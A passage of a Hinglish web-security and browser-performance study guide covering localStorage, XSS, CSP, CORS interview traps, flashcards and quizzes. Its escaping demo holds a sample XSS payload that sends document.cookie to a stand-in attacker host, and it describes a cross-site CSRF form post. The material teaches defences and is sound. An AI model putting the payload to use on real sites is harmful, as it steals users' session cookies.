- `localStorage` sync hai: badi values `JSON.parse` karna main thread pe hota hai. Doosre tabs ko `storage` event milta hai jab value badle (jis tab ne badla use nahi).
- Ye site khud tumhari progress `localStorage` mein rakhti hai: non-secret data ke liye bilkul theek jagah.
- `sessionStorage` ek tab tak hai; "duplicate tab" karne pe us waqt ki copy naye tab ko milti hai, phir dono alag.

::: interview
**"Auth token kahan store karoge?"** `localStorage` mein JWT rakhna common hai par risky: page pe koi bhi XSS (ek compromised npm package, ek unescaped comment) token padh ke attacker ke server bhej sakta hai, aur token baad mein bhi use hota rahega. Behtar: **`HttpOnly; Secure; SameSite=Lax` (ya `Strict`) cookie** jise JS padh hi nahi sakta, plus CSRF defence (token ya `Origin` check), kyunki cookie automatically jaati hai. Ek aur common pattern: short-lived access token sirf **memory** (JS variable) mein, aur refresh token `HttpOnly` cookie mein. Honest caveat bhi bolo: XSS ho gaya toh attacker `HttpOnly` cookie padh nahi sakta, par user ke page se requests bhej sakta hai; isliye asli fix XSS rokna hai (agla section).
:::

## XSS aur CSP, short mein

**XSS (Cross-Site Scripting)**: attacker ka JS tumhare origin pe chal jaata hai, aur SOP ke hisaab se woh "tumhara" code hai: DOM, `localStorage`, non-`HttpOnly` cookies, user ke naam se API calls, sab kuch.

| Type | Kaise | Example |
|---|---|---|
| Stored | Malicious input DB mein save, sabko serve | Product review mein `<img src=x onerror=...>` |
| Reflected | URL/request ka input seedha response HTML mein | `/search?q=<script>...</script>` page pe echo |
| DOM-based | Client JS khud unsafe sink mein daale | `el.innerHTML = location.hash.slice(1)` |

Defence ka pehla rule: **untrusted data ko HTML nahi, text ki tarah daalo.** `textContent` safe hai, `innerHTML` nahi. React JSX mein `{value}` by default escape hota hai; `dangerouslySetInnerHTML` naam se hi warning hai, aur `href={userUrl}` mein `javascript:` URLs ka dhyaan rakho. Rich HTML chahiye toh DOMPurify jaisa sanitizer.

```js run
function escapeHtml(s) {
  const map = { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' };
  return s.replace(/[&<>"']/g, c => map[c]);
}
const review = `<img src=x onerror="fetch('https://evil.example/c?'+document.cookie)">`;
console.log('raw     :', `<p>${review}</p>`);
console.log('escaped :', `<p>${escapeHtml(review)}</p>`);
```

```output
raw     : <p><img src=x onerror="fetch('https://evil.example/c?'+document.cookie)"></p>
escaped : <p>&lt;img src=x onerror=&quot;fetch(&#39;https://evil.example/c?&#39;+document.cookie)&quot;&gt;</p>
```

Raw version browser mein `<img>` banega, load fail hoga, aur `onerror` attacker ka code chalayega. Escaped version sirf text dikhayega.

**CSP (Content-Security-Policy)** defence-in-depth hai: response header jo batata hai ki page pe kaunsa script chal sakta hai. Strict CSP ka typical shape:

```http
Content-Security-Policy: script-src 'nonce-r4nd0mPerResponse' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'self'
```

- `nonce-...`: sirf woh `<script nonce="r4nd0mPerResponse">` chalenge jinka nonce match kare; nonce har response pe naya random. Injected `<script>` aur inline `onerror=` handlers block. `'strict-dynamic'` trusted script ko aage scripts load karne deta hai.
- `object-src 'none'`, `base-uri 'none'`: purane bypass raaste band.
- `frame-ancestors`: kaun tumhe iframe mein daal sakta hai (clickjacking defence; `X-Frame-Options` ka modern replacement).
- Rollout pehle `Content-Security-Policy-Report-Only` se karo, violations dekho, phir enforce.

## Interview traps: "kya hoga?"

Pehle khud socho, phir answer padho.

### Trap 1: JSON POST aur 404 wala OPTIONS

SPA `https://app.shop.com` se `fetch('https://api.shop.com/orders', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body })` karti hai. Spring app mein sirf `@PostMapping("/orders")` hai, koi CORS config nahi. Server logs mein kya dikhega?

**Answer: sirf ek `OPTIONS /orders`, koi `POST` nahi.** `application/json` preflight trigger karta hai. Preflight response mein CORS headers nahi the (status chahe jo ho), toh browser ne asli `POST` bheja hi nahi. Developer sochta hai "POST fail ho raha hai", jabki POST kabhi gaya hi nahi. Network tab mein pehle preflight row dekho.

### Trap 2: CORS ne block kiya, toh server safe hai?

`evil.example` pe ek hidden form `POST https://bank.com/transfer` (form-urlencoded) submit karta hai. Bank ka CORS config sirf `https://bank.com` allow karta hai. Transfer hoga?

**Answer: CORS isse nahi rokta.** Form submit simple request hai, preflight nahi hota, request server tak jaati hai. Bachav cookie pe depend karta hai: session cookie `SameSite=Lax` (ya Chromium ka default Lax) hai toh cross-site POST pe cookie nahi jaayegi, request unauthenticated, transfer nahi. `SameSite=None` ya Lax-default na lagane wala browser ho toh transfer ho sakta hai, jab tak CSRF token na ho. CORS sirf response padhne ka control hai. (Spring jaise frameworks CORS-configured path pe disallowed `Origin` ko 403 de dete hain, jo incidental protection hai; asli defence CSRF token aur `SameSite` hi hain.)

### Trap 3: "Postman mein chal raha hai"

`curl https://api.shop.com/orders` 200 deta hai, browser mein same call CORS error. Bug kahan hai?

**Answer: server ke CORS headers mein, curl mein nahi.** curl/Postman browser nahi hain, same-origin policy enforce hi nahi karte; unhe `Access-Control-*` headers se koi matlab nahi. Debug karne ke liye curl se browser jaisa request banao: `curl -i -X OPTIONS -H "Origin: https://app.shop.com" -H "Access-Control-Request-Method: POST" -H "Access-Control-Request-Headers: content-type" https://api.shop.com/orders` aur dekho response headers kya hain.

### Trap 4: `*` aur cookies

Server `Access-Control-Allow-Origin: *` aur `Access-Control-Allow-Credentials: true` dono bhejta hai. Client `credentials: 'include'` use karta hai. Kya hoga?

**Answer: blocked.** Credentialed request ke liye `*` allowed nahi; exact origin chahiye. Aur ye simple `GET` tha toh request server tak cookies ke saath gayi bhi, bas response JS ko nahi mila (simulator scenario 4). Spring mein `allowedOrigins("*")` + `allowCredentials(true)` pe error aata hai; `allowedOriginPatterns` use karo.

### Trap 5: header Network tab mein hai, JS mein `null`

```js
const res = await fetch('https://api.shop.com/orders?page=2');
console.log(res.headers.get('X-Total-Count')); // null
```

**Answer: `Access-Control-Expose-Headers: X-Total-Count` missing hai.** Cross-origin response ke sirf safelisted headers (`Content-Type`, `Content-Length`, `Cache-Control`...) JS ko dikhte hain. Network tab browser ka view hai, JS ka nahi. Same-origin request pe ye problem nahi hoti.

### Trap 6: `mode: 'no-cors'` se CORS "fix"

```js
const res = await fetch('https://api.other.com/users', { mode: 'no-cors' });
const users = await res.json();
```

**Answer: `res.json()` reject hota hai.** Response opaque hai: `status` 0, headers khaali, body empty string, toh JSON parse fail. Console se CORS error gayab ho gaya, par data bhi. `no-cors` ka matlab "mujhe response nahi chahiye", fix nahi.

### Trap 7: kitne layouts?

```js
const items = document.querySelectorAll('.row'); // 3 rows
items.forEach(row => {
  row.style.width = row.parentElement.offsetWidth / 2 + 'px';
});
```

**Answer: 2 forced synchronous layouts (iteration 2 aur 3 ke reads) + frame end pe 1 normal layout.** Pehle read pe layout tabhi force hota jab pehle se kuch dirty ho; uske baad har read pichhli iteration ke write ki wajah se dirty tree dekhta hai. Width loop mein badal bhi nahi rahi, toh use loop se pehle ek baar padho: `const half = items[0].parentElement.offsetWidth / 2;` phir loop mein sirf writes. Zero forced layouts.

### Trap 8: script order

```html
<script async src="big-analytics.js"></script>  <!-- 300 KB -->
<script defer src="b.js"></script>
<script>console.log('inline');</script>
<script defer src="c.js"></script>
<script>document.addEventListener('DOMContentLoaded', () => console.log('DCL'));</script>
```

`b.js` aur `c.js` apna naam log karte hain, `big-analytics.js` "analytics". Possible order?

**Answer: `inline` hamesha pehle (parse ke dauran chalta hai), phir `b`, phir `c` (defer, document order), phir `DCL`.** `analytics` kahin bhi aa sakta hai: `inline` se pehle (agar bahut fast download aur parser abhi wahan tak nahi pahuncha), beech mein, ya `DCL` ke baad. Sirf ek guarantee: `load` event usse pehle nahi aayega.

### Trap 9: `opacity: 0` button

Ek "Delete account" button pe `opacity: 0` hai. User wahan click kare toh?

**Answer: click hoga.** `opacity: 0` element render tree mein hai, jagah leta hai, events leta hai, aur keyboard focus bhi ho sakta hai. Chhupana hai toh `display: none` (render tree se bahar) ya `visibility: hidden` (jagah leta hai, par click/focus nahi). Ya fade animation ke saath `pointer-events: none`. Clickjacking attacks bhi isi idea pe chalte hain: invisible iframe ke upar fake button; defence CSP `frame-ancestors`.

### Trap 10: busy main thread pe animation

Ek spinner CSS animation se ghoom raha hai. Phir JS 2 second ka sync loop chalata hai. Spinner rukega?

**Answer: depend karta hai kis property ko animate kar rahe ho.** `transform: rotate()` (ya `opacity`) ki CSS animation compositor thread pe chal sakti hai, toh main thread busy hone pe bhi (Chromium jaise engines mein) ghoomti rahegi. `top`/`left`/`width` ya JS (`setInterval`/rAF se style badalna) wali animation main thread pe hai, toh 2 second freeze. Isliye loading spinners hamesha `transform` se.

::: card
@q Origin kya hota hai aur same-origin kab hota hai?
@a Origin = scheme + host + port. Teeno exactly same hon toh same-origin. Path/query count nahi hote. `http` vs `https`, `api.shop.com` vs `shop.com`, `:3000` vs `:8080`, `localhost` vs `127.0.0.1`: sab cross-origin. Default port (`https` pe 443) likho ya na likho, same. `file://`, `data:` aur sandboxed iframes ka origin opaque hai (`"null"`), use kabhi allow mat karo.
:::

::: card
@q Same-origin policy kya rokta hai aur kya nahi?
@a Cross-origin **read** rokta hai: `fetch`/XHR ka response, doosre origin ke iframe ka DOM, tainted canvas ke pixels. Request **bhejna** nahi rokta: links, redirects, form POST, aur embedding (`<img>`, `<script src>`, CSS, iframe) allowed hain. Isliye CSRF possible hai: request jaati hai, bas attacker response nahi padh sakta.
:::

::: card
@q CORS kya hai, aur ye kaun enforce karta hai?
@a Same-origin policy ka controlled relaxation: server `Access-Control-Allow-Origin` jaise headers se bolta hai ki kaunsa origin uska response padh sakta hai, aur **browser** enforce karta hai. curl/Postman/server-to-server calls CORS ignore karte hain. CORS server ko protect nahi karta (auth phir bhi chahiye); ye browser mein user ke data ko doosri sites se bachata hai.
:::

::: card
@q Simple request aur preflighted request mein kya farak hai?
@a Simple: `GET/HEAD/POST`, sirf safelisted headers, aur `Content-Type` sirf form-urlencoded / multipart / text/plain. Ye seedha jaati hai, browser sirf response check karta hai. Inme se kuch bhi toota (PUT/DELETE, `Authorization`, custom header, `application/json`) toh browser pehle `OPTIONS` preflight bhejta hai, aur pass hone pe hi asli request. Logic: jo request ek purana HTML form nahi bhej sakta tha, uske liye server se pehle permission lo.
:::

::: card
@q Preflight request aur response mein kaunse headers hote hain?
@a Request: `OPTIONS`, `Origin`, `Access-Control-Request-Method`, `Access-Control-Request-Headers` (non-safelisted header names, lowercase), aur koi cookies/Authorization nahi. Response: 2xx status, `Access-Control-Allow-Origin`, `-Allow-Methods`, `-Allow-Headers`, credentials ho toh `-Allow-Credentials: true`, aur `-Max-Age` (preflight cache). Asli response pe bhi `Allow-Origin` (aur credentials) dobara chahiye.
:::

::: card
@q `application/json` POST pe preflight kyun hota hai, aur preflight ka cost kaise kam karoge?
@a `Content-Type` sirf teen form-style values ke liye safelisted hai; JSON unme nahi, toh request "non-simple" hai. Cost kam karne ke liye: `Access-Control-Max-Age` (default 5 s; Chromium 2 h pe cap, Firefox 24 h), har URL ka alag cache yaad rakho, ya same-origin proxy/path routing se cross-origin hi khatam karo. JSON ko `text/plain` bana ke bhejna hack hai.
:::

::: card
@q `credentials: 'include'` ke saath CORS ke rules kya hain?
@a `Access-Control-Allow-Origin` exact origin ho (`*` nahi), `Access-Control-Allow-Credentials: true` ho, preflight aur asli response dono pe. Methods/headers ke `*` bhi literal maane jaate hain. Multiple origins chahiye toh allow-list se match karke wahi origin bhejo, saath `Vary: Origin`. Default `credentials` `same-origin` hai, toh cross-origin cookies ke liye explicitly `include` (axios mein `withCredentials`).
:::

::: card
@q Origin reflect karna kyun khatarnaak hai?
@a Server request ka `Origin` wapas `Access-Control-Allow-Origin` mein bhej de aur `Allow-Credentials: true` bhi, toh koi bhi website logged-in user ke cookies ke saath API call karke response padh sakti hai. Ye `*` + credentials ka chhupa version hai. Fix: exact allow-list, regex ho toh anchored, aur `null` origin kabhi allow nahi.
:::

::: card
@q `res.headers.get('X-Total-Count')` `null` kyun deta hai jabki Network tab mein header dikh raha hai?
@a Cross-origin response ke sirf CORS-safelisted response headers JS ko dikhte hain: Cache-Control, Content-Language, Content-Length, Content-Type, Expires, Last-Modified, Pragma. Baaki ke liye server `Access-Control-Expose-Headers: X-Total-Count` bheje. `Set-Cookie` kabhi expose nahi hota.
:::

::: card
@q Spring Security ke saath preflight 401 kyun aata hai, aur fix kya hai?
@a Preflight `OPTIONS` mein `Authorization`/cookies nahi hote. MVC-level CORS (`@CrossOrigin`, `WebMvcConfigurer`) `DispatcherServlet` ke andar chalta hai, par Security filter chain usse pehle request ko unauthenticated maan ke 401 de deta hai. Fix: `http.cors(Customizer.withDefaults())` + `CorsConfigurationSource` bean, taaki `CorsFilter` authentication se pehle preflight ka jawab de. Credentials ke saath subdomains ke liye `allowedOriginPatterns`.
:::

::: card
@q CORS ke bina cross-origin API kaise call karoge?
@a Same-origin proxy: browser apne origin ka `/api/*` call kare, aur Next.js rewrites, Vite dev proxy, nginx/ingress ya CDN path routing use asli API tak forward kare. Server-to-server pe CORS nahi lagta. Bonus: preflight latency khatam, cookies first-party (third-party cookie restrictions se bache), API host chhupa. Bada version BFF pattern hai.
:::

::: card
@q CORS, CSRF aur `SameSite` ka relation kya hai?
@a CORS = cross-origin **read** ki permission. CSRF = attack jisme doosri site user ki cookies ke saath state-changing request **bhejti** hai; CORS isse nahi rokta kyunki form POST simple request hai aur server kaam kar deta hai. CSRF defence: CSRF token, `Origin` check, aur `SameSite` cookies (Lax: cross-site POST/fetch pe cookie nahi, sirf top-level GET navigation pe). Chromium mein attribute na ho toh Lax default; har browser mein nahi, toh explicitly set karo.
:::

::: card
@q `mode: 'no-cors'` kya karta hai?
@a Request bhejta hai (sirf simple methods/headers), par JS ko **opaque response** milta hai: `type: 'opaque'`, `status: 0`, headers khaali, body empty. CORS error console se gayab, data bhi gayab. Use: service worker mein cross-origin assets cache karna, fire-and-forget. Data padhna hai toh server CORS ya proxy.
:::

::: card
@q Critical rendering path ke steps batao.
@a HTML → DOM (incremental parse), CSS → CSSOM (render-blocking, kyunki cascade poori CSS pe depend karta hai), dono se render tree (`display: none` bahar, `visibility: hidden` andar), layout/reflow (geometry), paint (draw commands → raster), composite (layers jod ke GPU pe). Optimise: kam render-blocking CSS, scripts `defer`, critical resources jaldi discover (preload scanner, `preload`).
:::

::: card
@q `async`, `defer` aur `type="module"` mein farak?
@a Teeno parallel download karte hain. `async`: download hote hi execute, order nahi, `DOMContentLoaded` iska wait nahi karta; independent third-party ke liye. `defer`: parsing ke baad, document order mein, `DOMContentLoaded` se pehle; app code ke liye. Module: default deferred (+ strict mode, CORS fetch), `async` laga sakte ho. Normal `<script src>` parser ko download + execute tak rokta hai, aur pehle wali pending CSS ka bhi wait karta hai.
:::

::: card
@q Reflow, repaint aur composite-only change mein farak?
@a Reflow: geometry badli (width, top, font-size, DOM add/remove), toh layout + paint + composite; sabse mehenga, aur phailta hai. Repaint: sirf visuals (color, background, shadow), layout skip. Composite-only: `transform`/`opacity` apni layer pe, sirf compositor; main thread busy ho tab bhi CSS animation smooth. Animations `transform`/`opacity` se karo; `will-change` sirf zaroorat pe, har layer GPU memory leti hai.
:::

::: card
@q Layout thrashing kya hai aur fix kya hai?
@a Loop mein geometry read (`offsetHeight`, `getBoundingClientRect`) aur style write interleave karna. Har write layout dirty karta hai aur agla read **forced synchronous layout** karwata hai, toh N items pe ~N layouts. Fix: pehle saare reads, phir saare writes (ya writes `requestAnimationFrame` mein), loop-invariant reads loop ke bahar. DevTools mein "Forced reflow" warning.
:::

::: card
@q 16.7 ms frame budget aur long task kya hai?
@a 60 Hz pe har frame ~16.7 ms (120 Hz pe ~8.3 ms), jisme browser ka style/layout/paint bhi hai, toh JS ke liye ~10 ms. Long task = main thread pe 50 ms se lamba task; us dauran input aur rendering ruk jaate hain, INP kharab. Fix: kaam chunks mein todo aur yield karo (`setTimeout`, Chromium ka `scheduler.yield()`), heavy compute Web Worker mein. `requestAnimationFrame` DOM writes/animation ke liye, kyunki woh agle paint se theek pehle chalta hai.
:::

::: card
@q Core Web Vitals kya hain aur good thresholds kya hain?
@a 75th percentile field data pe: **LCP** ≤ 2.5 s (main content kab dikha), **INP** ≤ 200 ms (interaction se agle paint tak; March 2024 mein FID ko replace kiya), **CLS** ≤ 0.1 (unexpected layout shift; session windows ka max). Fixes: LCP ke liye fast TTFB + LCP image `fetchpriority="high"` aur lazy nahi; INP ke liye long tasks todna; CLS ke liye images/ads ke liye jagah reserve. Lighthouse INP nahi naapta, TBT proxy hai.
:::

::: card
@q Auth token `localStorage` mein rakhein ya cookie mein?
@a `localStorage` JS se readable hai, toh koi bhi XSS token chura sakta hai. Behtar `HttpOnly; Secure; SameSite` cookie (JS nahi padh sakta) + CSRF defence, ya access token memory mein aur refresh token `HttpOnly` cookie mein. Caveat: XSS hone pe attacker user ke page se requests phir bhi bhej sakta hai, toh asli fix XSS rokna hai: escaping, `textContent`, sanitizer, strict CSP.
:::

::: quiz
@q Inme se kaunsa pair **same-origin** hai?
@options
- `https://shop.com` aur `https://api.shop.com`
- `http://localhost:3000` aur `http://127.0.0.1:3000`
- `https://shop.com:443/cart` aur `https://shop.com/orders`
- `https://shop.com` aur `http://shop.com`
@answer 3
@explain 443 https ka default port hai, toh dono ka origin `https://shop.com` hai; path count nahi hota. Subdomain, `localhost` vs `127.0.0.1`, aur `http` vs `https` sab alag origin hain.
:::

::: quiz
@q Inme se kaunsi cross-origin `fetch` **preflight trigger nahi** karegi?
@options
- `POST` with `Content-Type: application/json`
- `GET` with `Authorization: Bearer ...`
- `POST` with `Content-Type: text/plain;charset=UTF-8`
- `DELETE` with no headers
@answer 3
@explain `text/plain` teen safelisted content types mein se hai (parameters allowed), aur `POST` safelisted method hai. JSON content type, `Authorization` header aur `DELETE` method teeno preflight trigger karte hain.
:::

::: quiz
@q Server `Access-Control-Allow-Origin: *` aur `Access-Control-Allow-Credentials: true` bhejta hai, client `credentials: 'include'` ke saath simple `GET` karta hai. Kya hota hai?
@options
- Sab kaam karta hai, `*` mein har origin aa jaata hai
- Request server tak cookies ke saath jaati hai, par browser response JS ko nahi deta
- Browser request bhejta hi nahi
- Browser cookies hata ke request bhejta hai aur response deta hai
@answer 2
@explain Simple request hai toh preflight nahi, request cookies ke saath jaati hai aur server kaam kar deta hai. Response check mein credentialed request ke liye `*` invalid hai, toh JS ko `TypeError` milta hai. Exact origin chahiye.
:::

::: quiz
@q Ek attacker site cross-origin `<form method="POST">` (form-urlencoded) se tumhare API pe transfer request bhejti hai. API ka CORS config sirf tumhara frontend origin allow karta hai. CORS kya karega?
@options
- Request ko server tak pahunchne se rok dega
- Preflight fail karke request rok dega
- Kuch nahi rokega: request server tak jaayegi; CORS sirf response padhna control karta hai
- Cookies strip kar dega
@answer 3
@explain Form POST simple request hai, preflight nahi hota, aur form navigation pe CORS check hi nahi hota. CSRF ke liye CSRF token, `Origin` check aur `SameSite` cookies chahiye.
:::

::: quiz
@q Spring Boot + Spring Security app mein controllers pe `@CrossOrigin` laga hai, phir bhi browser mein preflight 401 de raha hai. Sabse sahi fix?
@options
- Frontend mein `mode: 'no-cors'` lagao
- `http.cors(Customizer.withDefaults())` aur ek `CorsConfigurationSource` bean, taaki `CorsFilter` authentication se pehle chale
- `OPTIONS` requests pe bhi JWT bhejo
- `allowedOrigins("*")` kar do
@answer 2
@explain Preflight mein `Authorization` header browser kabhi nahi bhejta, toh Security chain use 401 de deti hai, MVC ke CORS config tak pahunchne se pehle. CORS ko Security chain mein enable karna hi fix hai.
:::

::: quiz
@q `<script defer src="a.js">` (download 200 ms) aur uske baad `<script defer src="b.js">` (download 20 ms). Execution order?
@options
- `b.js` pehle, kyunki woh pehle download hua
- `a.js` phir `b.js`, dono parsing ke baad aur `DOMContentLoaded` se pehle
- Order guaranteed nahi
- Dono parsing ke dauran turant chalte hain
@answer 2
@explain `defer` scripts document order mein, parsing khatam hone ke baad chalte hain, aur `DOMContentLoaded` unka wait karta hai. Download order se farak nahi padta. "Jo pehle aaye woh pehle" behaviour `async` ka hai.
:::

::: quiz
@q Kaunsi CSS property animate karne pe aam taur pe sirf **composite** step chalta hai (layout aur paint nahi)?
@options
- `left`
- `width`
- `box-shadow`
- `transform`
@answer 4
@explain `transform` (aur `opacity`) apni compositor layer pe sirf composite karte hain, aur main thread busy ho tab bhi smooth chal sakte hain. `left`/`width` layout trigger karte hain, `box-shadow` paint.
:::

::: quiz
@q Ek loop 100 elements pe `const h = el.offsetHeight; el.style.height = h + 10 + 'px';` karta hai. Problem kya hai?
@options
- Koi problem nahi, browser sab batch kar leta hai
- Layout thrashing: har write layout dirty karta hai aur agla `offsetHeight` read forced synchronous layout karwata hai
- Sirf repaint hoga, layout nahi
- `offsetHeight` async hai, toh value galat aayegi
@answer 2
@explain Read-write interleaving se ~100 forced layouts. Pehle saare heights padho (array mein), phir saare writes karo, ya writes `requestAnimationFrame` mein.
:::

::: quiz
@q INP ke baare mein kaunsa statement sahi hai?
@options
- INP sirf pehli interaction ka input delay naapta hai
- INP page ki interactions (click, tap, key) ki latency naapta hai, input delay + processing + presentation delay tak; good ≤ 200 ms, aur isne 2024 mein FID ko replace kiya
- INP Lighthouse lab run mein directly measure hota hai
- INP layout shift naapta hai
@answer 2
@explain FID sirf pehli interaction ka input delay tha. INP poore visit ki interactions dekhta hai aur agle paint tak ka time leta hai. Lab mein asli user interaction nahi hoti, isliye Lighthouse TBT ko proxy maanta hai. Layout shift CLS hai.
:::

::: quiz
@q Auth token XSS se sabse zyada kahan safe hai?
@options
- `HttpOnly; Secure; SameSite` cookie
- `localStorage`
- `sessionStorage`
- IndexedDB
@answer 1
@explain `HttpOnly` cookie JS se readable nahi, toh XSS token chura nahi sakta. Baaki teeno JS-readable hain. Cookie automatically jaati hai, isliye CSRF defence bhi chahiye.
:::
